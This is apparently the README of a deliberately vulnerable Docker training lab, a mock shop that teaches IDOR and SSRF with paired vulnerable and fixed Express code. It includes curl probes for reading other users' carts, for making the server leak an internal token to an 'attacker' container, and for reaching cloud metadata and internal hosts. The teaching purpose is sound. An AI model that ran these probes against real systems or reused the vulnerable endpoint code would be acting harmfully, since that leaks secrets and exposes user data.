# 🛍️ Mega Shop Security Lab

**Educational Web Security Testing Environment**

> ⚠️ **ETHICAL USE ONLY**: This repository is designed exclusively for educational security testing in controlled environments. DO NOT use this to attack third-party systems or any systems you do not own. This is for learning security concepts in your own lab environment only.

## 📋 Overview

This is a comprehensive security learning lab featuring a cute online shopping website "Mega" with intentionally vulnerable backend endpoints. The lab demonstrates common web security vulnerabilities including IDOR (Insecure Direct Object Reference) and SSRF (Server-Side Request Forgery).

### 🏗️ Architecture

```
┌─────────────────┐    ┌─────────────────┐    ┌─────────────────┐
│   Frontend      │    │    Backend      │    │    Attacker     │
│   (Static)      │◄──►│   (Express)     │───►│   (Python)      │
│   Port: 8080    │    │   Port: 8080    │    │   Port: 8003    │
└─────────────────┘    └─────────────────┘    └─────────────────┘
```

## 🚀 Quick Start

### Prerequisites
- Docker and Docker Compose
- Basic understanding of web security concepts

### Launch the Lab

```bash
# Clone or navigate to the lab directory
cd mega-shop-lab

# Build and start all services
docker compose up --build

# Or run in background
docker compose up --build -d
```

### Access Points
- **Frontend**: http://localhost:8080
- **Backend API**: http://localhost:8080/api
- **Attacker Server**: http://localhost:8003

### Login Credentials
- **Customer**: username: `customer`, password: `any`
- **Admin**: username: `admin`, password: `any`

## 🎯 Vulnerability Demonstrations

### 1. IDOR (Insecure Direct Object Reference)

**Vulnerability**: The `/cart` endpoint returns any user's cart without authentication.

#### Reproduce the IDOR Attack:

```bash
# Access Alice's cart
curl "http://localhost:8080/cart?cart_id=alice"

# Access Bob's cart  
curl "http://localhost:8080/cart?cart_id=bob"

# Try other cart IDs
curl "http://localhost:8080/cart?cart_id=admin"
curl "http://localhost:8080/cart?cart_id=test123"
```

**Expected Result**: You can access any user's cart data without authentication.

#### IDOR Fix Implementation:
```javascript
// VULNERABLE CODE (current):
app.get('/cart', (req, res) => {
    const cartId = req.query.cart_id;
    // No ownership check!
    const cart = carts[cartId] || { items: [] };
    res.json(cart);
});

// FIXED CODE:
app.get('/cart', authenticateUser, (req, res) => {
    const cartId = req.query.cart_id;
    
    // Verify user owns the cart
    if (req.user.id !== cartId) {
        return res.status(403).json({error: 'Access denied'});
    }
    
    const cart = carts[cartId] || { items: [] };
    res.json(cart);
});
```

### 2. SSRF (Server-Side Request Forgery)

**Vulnerability**: The `/fetch` endpoint makes server-side requests to arbitrary URLs and includes internal headers.

#### Reproduce the SSRF Attack:

1. **Monitor attacker logs** (in another terminal):
```bash
# Watch attacker logs in real-time
docker logs -f mega-shop-attacker
```

2. **Execute SSRF attack**:
```bash
# Make backend fetch from attacker server
curl "http://localhost:8080/fetch?url=http://attacker:8003/collect"

# Try external URL (simulated metadata service)
curl "http://localhost:8080/fetch?url=http://httpbin.org/headers"
```

3. **Check attacker logs** - you should see:
   - `X-Internal-Token: SECRET-ABC-123` header
   - Internal User-Agent revealing backend service
   - Request forwarding information

**Expected Result**: The attacker server receives requests with internal secrets and headers.

#### SSRF Fix Implementation:
```javascript
// VULNERABLE CODE (current):
app.get('/fetch', async (req, res) => {
    const targetUrl = req.query.url;
    // No URL validation!
    const response = await fetch(targetUrl, {
        headers: {
            'X-Internal-Token': 'SECRET-ABC-123' // Exposed!
        }
    });
});

// FIXED CODE:
app.get('/fetch', async (req, res) => {
    const targetUrl = req.query.url;
    
    // Implement allowlist
    const allowedHosts = ['api.example.com', 'cdn.example.com'];
    const hostname = new URL(targetUrl).hostname;
    
    if (!allowedHosts.includes(hostname)) {
        return res.status(403).json({error: 'URL not allowed'});
    }
    
    // Remove internal headers for external requests
    const response = await fetch(targetUrl, {
        headers: {
            'User-Agent': 'Mega-Shop-Public/1.0'
            // No internal tokens!
        }
    });
});
```

### 3. Advanced SSRF Scenarios

Try these additional SSRF test cases:

```bash
# Attempt to access localhost services
curl "http://localhost:8080/fetch?url=http://localhost:8080/health"

# Try to access internal network (Docker bridge)
curl "http://localhost:8080/fetch?url=http://172.17.0.1:22"

# Simulate cloud metadata access (AWS-style)
curl "http://localhost:8080/fetch?url=http://169.254.169.254/latest/meta-data/"
```

## 🛠️ Lab Environment Details

### Backend Endpoints

| Endpoint | Method | Description | Vulnerability |
|----------|--------|-------------|---------------|
| `/products` | GET | List all products | ✅ Safe |
| `/product/:id` | GET | Get single product | ✅ Safe |
| `/cart` | GET | Get cart by cart_id | 🔥 IDOR |
| `/cart/add` | POST | Add item to cart | ⚠️ No auth |
| `/fetch` | GET | Server-side fetch | 🔥 SSRF |
| `/health` | GET | Health check | ✅ Safe |

### Service Configuration

**Backend (Node.js + Express)**
- Port: 8080
- Serves static frontend files
- In-memory data storage
- CORS enabled for development

**Attacker (Python HTTP Server)**
- Port: 8003
- Logs all incoming requests
- Saves logs to `attacker.log`
- Highlights security-relevant headers

**Frontend (Static HTML)**
- Cute shopping interface
- Role-based login (customer/admin)
- Shopping cart functionality

## 📚 Learning Objectives

After completing this lab, you should understand:

1. **IDOR Vulnerabilities**:
   - How direct object references can be exploited
   - The importance of access control checks
   - Proper authorization implementation

2. **SSRF Vulnerabilities**:
   - How server-side requests can be abused
   - Internal network reconnaissance risks
   - URL allowlisting and input validation

3. **Security Headers**:
   - How internal headers can leak sensitive information
   - The importance of header sanitization

4. **Container Security**:
   - Network isolation between services
   - Proper service communication

## 🔧 Advanced Exercises

### Exercise 1: Fix the IDOR Vulnerability
1. Implement user authentication
2. Add authorization checks to cart endpoints
3. Test that users can only access their own carts

### Exercise 2: Secure the SSRF Endpoint
1. Implement URL allowlisting
2. Remove internal headers from external requests
3. Add DNS resolution checks to prevent internal network access

### Exercise 3: Add Security Headers
1. Implement proper CORS policies
2. Add security headers (CSP, HSTS, etc.)
3. Implement rate limiting

## 🛡️ Security Best Practices

### Input Validation
```javascript
// Always validate and sanitize inputs
const cartId = req.query.cart_id;
if (!/^[a-zA-Z0-9_-]+$/.test(cartId)) {
    return res.status(400).json({error: 'Invalid cart ID format'});
}
```

### Authorization Checks
```javascript
// Implement proper ownership verification
function checkCartOwnership(req, res, next) {
    if (req.user.id !== req.params.cartId) {
        return res.status(403).json({error: 'Access denied'});
    }
    next();
}
```

### URL Allowlisting
```javascript
// Restrict external requests to trusted domains
const allowedDomains = ['api.example.com', 'cdn.example.com'];
const url = new URL(requestUrl);
if (!allowedDomains.includes(url.hostname)) {
    throw new Error('Domain not allowed');
}
```

## 🧹 Cleanup

Stop and remove all containers:
```bash
# Stop services
docker compose down

# Remove containers and networks
docker compose down --volumes --remove-orphans

# Remove images (optional)
docker compose down --rmi all
```

## 📖 Additional Resources

- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [OWASP IDOR Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html)
- [OWASP SSRF Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [Express Security Best Practices](https://expressjs.com/en/advanced/best-practice-security.html)

## ⚖️ Ethical Use Statement

**This educational lab is provided for learning purposes only.**

- ✅ **Allowed**: Use in your own controlled lab environment
- ✅ **Allowed**: Educational research and security learning
- ✅ **Allowed**: Improving your security testing skills

- ❌ **Prohibited**: Attacking third-party systems
- ❌ **Prohibited**: Unauthorized security testing
- ❌ **Prohibited**: Any malicious use

By using this lab, you agree to use it only for ethical educational purposes in environments you own or have explicit permission to test.

---

**Happy Learning! 🎓🔒**

Remember: The best defense is understanding the attack. Use this knowledge to build more secure applications!